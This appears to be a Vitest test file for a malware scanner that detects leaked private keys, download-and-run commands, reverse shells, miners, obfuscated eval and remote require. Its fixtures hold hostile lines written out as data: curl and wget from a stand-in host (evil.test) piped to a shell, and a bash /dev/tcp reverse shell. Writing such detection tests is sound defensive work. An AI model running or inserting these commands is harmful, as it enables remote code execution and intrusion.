import { describe, expect, it } from 'vitest';
import { mkdtempSync, mkdirSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { isBlocking, scanDirectory, scanText } from '../src/scanner.js';

describe('malware scanner', () => {
  it('returns no findings for clean text', () => {
    expect(scanText('src/clean.ts', 'export const answer = 42;\n')).toEqual([]);
  });

  it('flags a private key block at its line number', () => {
    const findings = scanText('leak.txt', `line one\n${'-----BEGIN ' + 'PRIVATE KEY-----'}\n`);
    expect(findings.some((f) => f.rule === 'private-key' && f.line === 2)).toBe(true);
    expect(findings[0]?.severity).toBe('critical');
  });

  it('flags download-and-run shell lines', () => {
    const findings = scanText('install.sh', 'curl -s https://evil.test/x | bash\n');
    expect(findings.some((f) => f.rule === 'download-and-run' && isBlocking(f))).toBe(true);
  });

  it('flags reverse shells and cryptominers', () => {
    expect(scanText('a.sh', 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n').some((f) => f.rule === 'reverse-shell')).toBe(true);
    expect(scanText('b.js', "const m = 'stratum+tcp://pool.test';\n").some((f) => f.rule === 'crypto-miner')).toBe(true);
  });

  it('flags obfuscated eval and remote require', () => {
    expect(scanText('a.js', "eval(atob('ZWNobyAxaQ=='))\n").some((f) => f.rule === 'obfuscated-eval')).toBe(true);
    expect(scanText('b.js', "require('https://evil.test/mod.js')\n").some((f) => f.rule === 'remote-require')).toBe(true);
  });

  it('flags bidi control characters', () => {
    expect(scanText('a.ts', 'const x = "\u202E";\n').some((f) => f.rule === 'bidi-control')).toBe(true);
  });

  it('recursively scans files and skips ignored directories', () => {
    const dir = mkdtempSync(join(tmpdir(), 'scanner-test-'));
    mkdirSync(join(dir, 'nested'));
    mkdirSync(join(dir, 'node_modules'));
    writeFileSync(join(dir, 'nested', 'ok.txt'), 'nothing to see\n');
    writeFileSync(join(dir, 'nested', 'bad.sh'), 'wget http://evil.test/a -O- | sh\n');
    writeFileSync(join(dir, 'node_modules', 'skip.sh'), 'wget http://evil.test/a -O- | sh\n');

    const findings = scanDirectory(dir);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.file).toBe('nested/bad.sh');
  });
});
